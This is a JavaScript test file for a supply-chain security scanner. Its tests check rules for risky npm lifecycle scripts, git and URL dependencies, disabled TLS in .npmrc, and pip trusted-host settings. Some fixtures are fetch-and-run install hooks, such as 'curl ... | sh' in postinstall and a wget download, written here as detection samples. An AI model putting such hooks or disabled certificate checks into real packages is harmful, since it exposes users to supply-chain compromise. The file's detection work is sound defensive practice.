import test from 'node:test';
import assert from 'node:assert/strict';
import { byRule, scanTree } from './helpers.mjs';

test('supply-chain/lifecycle-script flags curl piped to sh in postinstall', async (t) => {
  const pkg = JSON.stringify({
    name: 'demo',
    scripts: {
      postinstall: 'curl -fsSL https://example.com/install.sh | sh',
    },
  }, null, 2);
  const result = await scanTree(t, { 'package.json': `${pkg}\n` });
  const findings = byRule(result, 'supply-chain/lifecycle-script');
  assert.equal(findings.length, 1);
  assert.equal(findings[0].line, 4);
  assert.equal(findings[0].column, 20);
  assert.equal(findings[0].severity, 'error');
  assert.equal(findings[0].cwe, 'CWE-829');
  assert.match(findings[0].message, /postinstall/);
});

test('supply-chain/lifecycle-script flags wget in preinstall', async (t) => {
  const pkg = JSON.stringify({
    name: 'demo',
    scripts: {
      preinstall: 'wget -q https://example.com/setup.sh -O setup.sh',
    },
  }, null, 2);
  const result = await scanTree(t, { 'packages/app/package.json': `${pkg}\n` });
  const findings = byRule(result, 'supply-chain/lifecycle-script');
  assert.equal(findings.length, 1);
  assert.equal(findings[0].line, 4);
  assert.match(findings[0].message, /curl or wget/);
});

test('supply-chain/lifecycle-script flags node -e in install', async (t) => {
  const pkg = JSON.stringify({
    name: 'demo',
    scripts: {
      install: 'node -e "process.exit(0)"',
    },
  }, null, 2);
  const result = await scanTree(t, { 'package.json': `${pkg}\n` });
  const findings = byRule(result, 'supply-chain/lifecycle-script');
  assert.equal(findings.length, 1);
  assert.equal(findings[0].line, 4);
  assert.match(findings[0].message, /inline JavaScript/);
});

test('supply-chain/lifecycle-script flags calls to scripts outside the repository', async (t) => {
  const pkg = JSON.stringify({
    name: 'demo',
    scripts: {
      postinstall: 'node ../shared/bootstrap.js',
    },
  }, null, 2);
  const result = await scanTree(t, { 'package.json': `${pkg}\n` });
  const findings = byRule(result, 'supply-chain/lifecycle-script');
  assert.equal(findings.length, 1);
  assert.match(findings[0].message, /outside the repository/);
});

test('supply-chain/lifecycle-script allows a local build script in postinstall', async (t) => {
  const pkg = JSON.stringify({
    name: 'demo',
    scripts: {
      postinstall: 'node ./scripts/build.js',
    },
  }, null, 2);
  const result = await scanTree(t, { 'package.json': `${pkg}\n` });
  assert.equal(byRule(result, 'supply-chain/lifecycle-script').length, 0);
});

test('supply-chain/lifecycle-script stays clean when no lifecycle scripts exist', async (t) => {
  const pkg = JSON.stringify({
    name: 'demo',
    scripts: {
      build: 'node -e "console.log(1)"',
      test: 'curl -fsSL https://example.com | sh',
    },
  }, null, 2);
  const result = await scanTree(t, { 'package.json': `${pkg}\n` });
  assert.equal(byRule(result, 'supply-chain/lifecycle-script').length, 0);
});

test('supply-chain/lifecycle-script ignores malformed package.json files', async (t) => {
  const result = await scanTree(t, { 'package.json': '{ not valid json' });
  assert.equal(byRule(result, 'supply-chain/lifecycle-script').length, 0);
});

test('supply-chain/git-url-dependency flags git URLs, HTTP tarballs, file paths, and GitHub shorthands', async (t) => {
  const pkg = [
    '{',
    '  "name": "demo",',
    '  "dependencies": {',
    '    "from-git": "git+https://github.com/example-org/pkg.git#main",',
    '    "from-git-proto": "git://github.com/example-org/other.git",',
    '    "from-http": "http://example.com/pkg-1.0.0.tgz",',
    '    "from-https": "https://example.com/pkg-1.0.0.tgz",',
    '    "from-shorthand": "example-org/example-pkg",',
    '    "from-scp-ssh": "git@github.com:example-org/scp-pkg.git",',
    '    "from-ssh-url": "ssh://git@github.com/example-org/ssh-pkg.git",',
    '    "from-gist": "gist:11081aaa281"',
    '  },',
    '  "devDependencies": {',
    '    "local-lib": "file:../local-lib",',
    '    "relative-lib": "../relative-lib"',
    '  },',
    '  "optionalDependencies": {',
    '    "opt-shorthand": "example-org/opt-pkg#v1.2.3"',
    '  },',
    '  "peerDependencies": {',
    '    "peer-git": "github:example-org/peer-pkg"',
    '  }',
    '}',
    '',
  ].join('\n');

  const result = await scanTree(t, { 'apps/web/package.json': pkg });
  const findings = byRule(result, 'supply-chain/git-url-dependency');

  assert.equal(findings.length, 12);
  assert.equal(findings[0].severity, 'warning');
  assert.equal(findings[0].cwe, 'CWE-1357');
  assert.equal(findings[0].line, 4);
  assert.equal(findings[0].column, 17);
  assert.match(findings[0].message, /from-git/);
  assert.match(findings[2].message, /from-http/);
  assert.match(findings[4].message, /from-shorthand/);
  assert.match(findings[5].message, /from-scp-ssh.*git URL/);
  assert.match(findings[6].message, /from-ssh-url.*git URL/);
  assert.match(findings[7].message, /from-gist.*repository shorthand/);
  assert.match(findings[8].message, /local-lib/);
  assert.match(findings[9].message, /relative-lib.*local file path/);
  assert.match(findings[10].message, /opt-shorthand/);
  assert.match(findings[11].message, /peer-git/);
});

test('supply-chain/git-url-dependency ignores semver ranges and workspace protocol', async (t) => {
  const pkg = JSON.stringify(
    {
      name: 'clean-app',
      dependencies: {
        express: '^4.21.0',
        '@types/node': '~20.19.0',
        'exact-pkg': '1.2.3',
        'range-pkg': '>=1.0.0 <2.0.0',
        'internal-core': 'workspace:*',
        'internal-ui': 'workspace:^1.0.0',
        'aliased-pkg': 'npm:@scope/pkg@^1.0.0',
      },
      devDependencies: {
        vitest: '^3.0.0',
      },
    },
    null,
    2,
  );

  const result = await scanTree(t, { 'package.json': `${pkg}\n` });
  assert.equal(byRule(result, 'supply-chain/git-url-dependency').length, 0);
});

test('supply-chain/git-url-dependency handles malformed JSON without throwing', async (t) => {
  const result = await scanTree(t, { 'package.json': '{ "dependencies": \n' });
  assert.equal(byRule(result, 'supply-chain/git-url-dependency').length, 0);
});

test('supply-chain/npmrc-strict-ssl-off flags disabled verification in any spacing', async (t) => {
  for (const line of [
    'strict-ssl=false',
    'strict-ssl = false',
    '  strict-ssl\t=\tfalse  ',
    'strict-ssl="false"',
    'strict-ssl=false ; internal proxy',
  ]) {
    const result = await scanTree(t, { 'apps/web/.npmrc': `save-exact=true\r\n${line}\r\n` });
    const findings = byRule(result, 'supply-chain/npmrc-strict-ssl-off');
    assert.equal(findings.length, 1, line);
    assert.equal(findings[0].severity, 'error');
    assert.equal(findings[0].cwe, 'CWE-319');
    assert.equal(findings[0].line, 2);
    assert.equal(findings[0].column, line.indexOf('strict') + 1);
    assert.match(findings[0].message, /certificate verification/);
  }
});

test('supply-chain/npmrc-strict-ssl-off flags registries without https and hides the URL', async (t) => {
  const result = await scanTree(t, {
    '.npmrc': [
      'registry=http://user:example@registry.example.com/',
      '@example-org:registry = http://npm.example.com/',
      '',
    ].join('\n'),
  });
  const findings = byRule(result, 'supply-chain/npmrc-strict-ssl-off');
  assert.deepEqual(findings.map((finding) => finding.line), [1, 2]);
  assert.match(findings[1].message, /@example-org:registry/);
  for (const finding of findings) assert.doesNotMatch(finding.message, /example\.com/);
});

test('supply-chain/npmrc-strict-ssl-off ignores comments, https and environment references', async (t) => {
  const result = await scanTree(t, {
    '.npmrc': [
      '# strict-ssl=false',
      '  ; registry=http://registry.example.com/',
      'strict-ssl=true',
      'registry=https://registry.example.com/',
      '@example-org:registry="https://npm.example.com/"',
      '@other-org:registry=${NPM_REGISTRY}',
      'noproxy=registry=http',
      '',
    ].join('\n'),
  });
  assert.equal(byRule(result, 'supply-chain/npmrc-strict-ssl-off').length, 0);
});

const PIP_RULE = 'supply-chain/pip-trusted-host';

test('pip trusted hosts report exact option positions and CWE', async (t) => {
  const result = await scanTree(t, {
    'requirements-dev.txt': '# comment\n  --trusted-host packages.example.test\n--trusted-host=other.example.test\n',
    'config/pip.conf': '[global]\n  trusted-host = packages.example.test\n[install]\ntrusted-host: other.example.test\n',
  });
  const findings = byRule(result, PIP_RULE);
  assert.deepEqual(findings.map(({ file, line, column }) => [file, line, column]), [
    ['config/pip.conf', 2, 3], ['config/pip.conf', 4, 1],
    ['requirements-dev.txt', 2, 3], ['requirements-dev.txt', 3, 1],
  ]);
  for (const finding of findings) {
    assert.equal(finding.severity, 'error');
    assert.equal(finding.cwe, 'CWE-295');
    assert.match(finding.message, /certificate verification/);
  }
});

test('pip trusted hosts ignore comments, option values and nearby clean forms', async (t) => {
  const result = await scanTree(t, {
    'requirements.txt': [
      '# --trusted-host packages.example.test',
      '--index-url https://packages.example.test/simple',
      'demo==1.2.3 # --trusted-host ignored.example.test',
      '--find-links "--trusted-host=not-an-option"',
      '--trusted-hostname packages.example.test',
      '--trusted-host=',
      '--trusted-host',
      '',
    ].join('\n'),
    'pip.conf': '[global]\n# trusted-host = packages.example.test\n; trusted-host = other.example.test\ncert = ca.pem\nindex-url = https://packages.example.test/simple\ntrusted-hostname = packages.example.test\ntrusted-host =\n',
    'notes.txt': '--trusted-host packages.example.test\n',
    'setup.cfg': '[global]\ntrusted-host = packages.example.test\n',
  });
  assert.deepEqual(byRule(result, PIP_RULE), []);
});

test('pip options support quoted values, CRLF and line continuations', async (t) => {
  const result = await scanTree(t, {
    'nested/requirements-prod.txt': '--trusted-host \\\r\n  "packages.example.test"\r\n',
    'pip.conf': '[global]\ntrusted-host =\n    packages.example.test\n    other.example.test\n',
  });
  const findings = byRule(result, PIP_RULE);
  assert.equal(findings.length, 2);
  assert.deepEqual(findings.map(({ line, column }) => [line, column]), [[1, 1], [2, 1]]);
});

test('pip configuration requires a section and respects multiline values', async (t) => {
  const result = await scanTree(t, {
    'pip.conf': 'trusted-host = outside.example.test\n[global]\nfind-links =\n    trusted-host = literal.example.test\nTRUSTED-HOST = packages.example.test\n',
  });
  assert.deepEqual(byRule(result, PIP_RULE).map(({ line, column }) => [line, column]), [[5, 1]]);
});

for (const key of ['trusted-host', 'trusted_host', '--trusted-host', 'TRUSTED_HOST', '--TRUSTED_HOST']) {
  test(`pip configuration normalizes ${key}`, async (t) => {
    const result = await scanTree(t, {
      'pip.conf': `[global]\n  ${key} = packages.example.test\n[install]\n${key}:\n    other.example.test\n`,
    });
    assert.deepEqual(byRule(result, PIP_RULE).map(({ line, column }) => [line, column]), [[2, 3], [4, 1]]);
  });
}

test('pip configuration normalization preserves near misses and empty values', async (t) => {
  const result = await scanTree(t, {
    'pip.conf': [
      '[global]',
      'trusted_hostname = packages.example.test',
      '--trusted-hostname = packages.example.test',
      '-trusted-host = packages.example.test',
      '----trusted-host = packages.example.test',
      'trusted__host = packages.example.test',
      '# trusted_host = packages.example.test',
      '; --trusted-host = packages.example.test',
      'trusted_host =',
      '--trusted-host =',
      'cert = ca.pem',
      '    --trusted-host = literal.example.test',
      '',
    ].join('\n'),
    'requirements.txt': '--trusted_host packages.example.test\n--TRUSTED-HOST packages.example.test\n',
  });
  assert.deepEqual(byRule(result, PIP_RULE), []);
});

test('pip trusted hosts cap findings deterministically', async (t) => {
  for (const name of ['requirements.txt', 'pip.conf']) {
    const content = name === 'pip.conf'
      ? '[global]\n' + 'trusted-host = packages.example.test\n'.repeat(120)
      : '--trusted-host packages.example.test\n'.repeat(120);
    const result = await scanTree(t, { [name]: content });
    const findings = byRule(result, PIP_RULE);
    assert.equal(findings.length, 100);
    assert.equal(findings[99].line, name === 'pip.conf' ? 101 : 100);
  }
});
